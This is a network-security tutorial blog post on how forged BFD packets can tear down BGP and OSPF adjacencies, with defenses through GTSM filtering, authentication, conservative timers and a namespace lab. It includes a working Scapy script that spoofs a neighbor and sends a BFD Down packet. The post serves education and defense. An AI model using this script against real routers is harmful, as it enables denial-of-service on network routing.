---
title: "BFD under attack: tearing down BGP and OSPF neighbors with a single packet"
description: "BFD detects link failures in tens of milliseconds, but a single forged UDP packet is enough to tear down the session and take BGP and OSPF with it. How it works, how it is attacked, and how to defend it with GTSM and authentication."
slug: "bfd-security-authentication"
date: 2026-12-23T09:00:00+02:00
lastmod: 2026-12-24T18:00:00+01:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - Attacks
    - Hardening
keywords:
    - BFD
    - Bidirectional Forwarding Detection
    - GTSM
    - BGP
    - OSPF
    - denial of service
image: "cover-en.jpg"
toc: true
math: true
links:
  - title: "RFC 5880 — Bidirectional Forwarding Detection (BFD)"
    description: "The base BFD specification: state machine, timers, discriminators, and authentication mechanisms."
    website: https://www.rfc-editor.org/rfc/rfc5880
  - title: "RFC 5881 — BFD for IPv4 and IPv6 (Single Hop)"
    description: "BFD transport over UDP port 3784 with TTL 255 for direct links."
    website: https://www.rfc-editor.org/rfc/rfc5881
  - title: "RFC 5883 — BFD for Multihop Paths"
    description: "BFD over UDP port 4784 for multi-hop paths, where the TTL check is no longer enough."
    website: https://www.rfc-editor.org/rfc/rfc5883
  - title: "RFC 5082 — The Generalized TTL Security Mechanism (GTSM)"
    description: "The principle of accepting only packets with TTL 255 to guarantee the sender is one hop away."
    website: https://www.rfc-editor.org/rfc/rfc5082
---

## Why it matters

BGP and OSPF detect failures with their own timers: BGP's hold time is normally 90 seconds, OSPF's dead
interval is 40. Too slow if you are carrying voice or financial traffic. **BFD** (RFC 5880) exists for
this: a very lightweight keepalive protocol, independent of routing, that exchanges packets every
few tens of milliseconds and declares a link dead in under a second. When BFD goes down, it notifies
BGP, OSPF, or IS-IS, which immediately drop the adjacency and converge onto the backup path.

That coupling is also the risk. If the BFD session is the kill switch for routing, anyone who
can knock it down takes out BGP and OSPF with a single packet, without ever touching a single
routing protocol message. It is the same family of problems as
[TCP reset injection]({{< relref "post/tcp-reset-injection-rfc5961" >}}), but with a much more
sensitive target: the control plane of the entire network.

## How it works

Two routers establish a BFD session with a three-way handshake through the states
`Down → Init → Up`. Each side picks a 32-bit **My Discriminator** and, once it learns the peer's,
puts it in **Your Discriminator**. After that, control packets travel over
UDP/3784 with TTL 255 (single hop, RFC 5881). The detection time is

$$T_{detect} = \text{DetectMult} \cdot \max(\text{RequiredMinRxInterval}_{locale},\ \text{DesiredMinTxInterval}_{remoto})$$

With 50 ms intervals and `DetectMult = 3`, a failure is declared after 150 ms. The flip side:
at that speed, simply *losing* three packets is enough to drop the session, and just a few
milliseconds of congestion or a saturated control-plane CPU can trigger a flap.

```mermaid
stateDiagram-v2
    [*] --> Down
    Down --> Init: packet received, remote Down
    Init --> Up: remote Init or Up
    Up --> Down: T_detect expired
    Up --> Down: packet with AdminDown/Down state
    Init --> Down: T_detect expired
```

The `Up → Down` transition also fires if a packet arrives claiming state `Down`: that is the
lever for the attack.

## The attack

Unauthenticated BFD accepts any packet with the right discriminators. On a direct link,
these values can be read in the clear with `tcpdump`; over a longer path, My Discriminator is a
32-bit number, though routers often assign them sequentially, making them predictable. The forged
packet declares state `Down` with the neighbor's source IP:

```python
from scapy.all import IP, UDP, Raw, send
import struct

SRC, DST = "192.0.2.1", "192.0.2.2"      # legitimate neighbor -> victim
MY_DISC, YOUR_DISC = 0x1A2B3C4D, 0x11223344   # read with tcpdump -i eth0 udp port 3784

vers_diag = (1 << 5) | 0                 # version 1, diagnostic 0
state_flags = (1 << 6)                   # Down state (1), no flags
pkt = struct.pack("!BBBBIIIII", vers_diag, state_flags, 3, 24,
                  MY_DISC, YOUR_DISC, 50000, 50000, 0)

# TTL 255 is mandatory to be accepted: works only if the attacker is on the link
send(IP(src=SRC, dst=DST, ttl=255) / UDP(sport=49152, dport=3784) / Raw(pkt))
```

A TTL of 255 only works for an attacker *on the same segment* (or behind an unfiltered
tunnel, see [GRE/IP-in-IP]({{< relref "post/gre-ipip-tunnel-security" >}})). Remotely, the
packet arrives with a lower TTL and GTSM drops it. Multihop BFD (UDP/4784, RFC 5883), however, cannot
apply that check, leaving guessing the discriminators as the only hurdle. The outcome is the same
as a reset: session down, BGP adjacency torn down, routes withdrawn, forced reconvergence. Repeated every
second, it keeps the network permanently flapping.

## The defense

Three layers, starting from the cheapest. First, **GTSM** (RFC 5082): accept single-hop BFD only with
TTL 255 and only from known neighbors, and block UDP/3784 and 4784 from everyone else. Second,
**keyed SHA1** or **meticulous keyed SHA1** authentication (RFC 5880 §6.7): every packet carries a digest
covering a shared key and a sequence number, so injection and replay both fail.
Third, flap **dampening**, so any residual attack does not turn every drop into a
full reconvergence.

```nft {hl_lines=[4,5,6]}
table inet bfd_guard {
    chain input {
        type filter hook input priority 0;
        udp dport 3784 ip ttl != 255 drop
        udp dport 3784 ip saddr != { 192.0.2.1, 192.0.2.5 } drop
        udp dport 4784 ip saddr != { 198.51.100.7 } drop
    }
}
```

The highlighted lines drop single-hop BFD with a TTL other than 255 or from unexpected sources, and
restrict multihop to the expected peer only. With FRRouting, you tune the timers:

```conf {hl_lines=[4,5]}
bfd
 peer 192.0.2.1 interface eth1
  detect-multiplier 3
  receive-interval 300
  transmit-interval 300
  no shutdown
 !
!
router bgp 65001
 neighbor 192.0.2.1 remote-as 65002
 neighbor 192.0.2.1 bfd
```

The 300 ms intervals (highlighted) are a defensive choice: at 50 ms, a few milliseconds of
jitter are enough for a false positive, and wider intervals shrink the window in which a forged
burst puts the session at risk. FRRouting does not implement BFD authentication in its most
common versions: where you need it, either use platforms that support it (keyed SHA1 on many
carrier-class routers) or protect the link at layer 2 with
[MACsec]({{< relref "post/macsec-layer2-encryption" >}}). As for trusting neighbors, the same rule from
[control plane policing]({{< relref "post/control-plane-policing" >}}) applies: rate-limit traffic to the
CPU so a BFD flood cannot starve the legitimate session.

## Lab

With two FRRouting routers in two namespaces connected by a veth pair and a third namespace as the intruder:

1. Establish a BGP session with BFD and verify the `up` state with `vtysh -c "show bfd peers"`.
2. From the third node, on the same segment, send the script's packet using the discriminators
   read from `tcpdump`. What happens to the BGP session?
3. Apply the nftables rule and repeat. What changes if the attacker is two hops further away?

{{< rawhtml >}}
<details><summary>Solution</summary>
<ol>
<li><code>show bfd peers</code> shows <code>Status: up</code> with the local and remote discriminators;
these are the same values that <code>tcpdump -i eth1 udp port 3784</code> exposes in the clear.</li>
<li>The BFD session transitions to <code>down</code> upon receiving the packet with state Down, and FRR
immediately tears down the BGP adjacency: <code>show bgp summary</code> shows the neighbor in <code>Idle</code>
without any hold time expiring.</li>
<li>On the same segment nothing changes: the script uses the neighbor's IP as the source and TTL 255, so
the packet passes both filters. There you need BFD authentication or MACsec. If the attacker is two hops further away, the TTL arrives at 253 or less and <code>ip ttl != 255</code>
drops it anyway: the GTSM check makes single-hop unreachable remotely.</li>
</ol>
</details>
{{< /rawhtml >}}

## Conclusion

BFD is a classic example of a protocol whose main strength (speed) is also its attack surface:
a single plausible packet pushes an entire network into reconvergence. The defenses are cheap: GTSM and
source filtering as a baseline, keyed SHA1 authentication where the platform supports it, conservative
timers, and dampening so a false positive does not turn into an outage. Just like with
[OSPF]({{< relref "post/ospf-security-authentication" >}}) and
[BGP]({{< relref "post/bgp-security-rpki" >}}), the principle is simple: never trust the segment.

**Next in the series:** [Back to the roadmap]({{< relref "post/network-security-roadmap" >}})
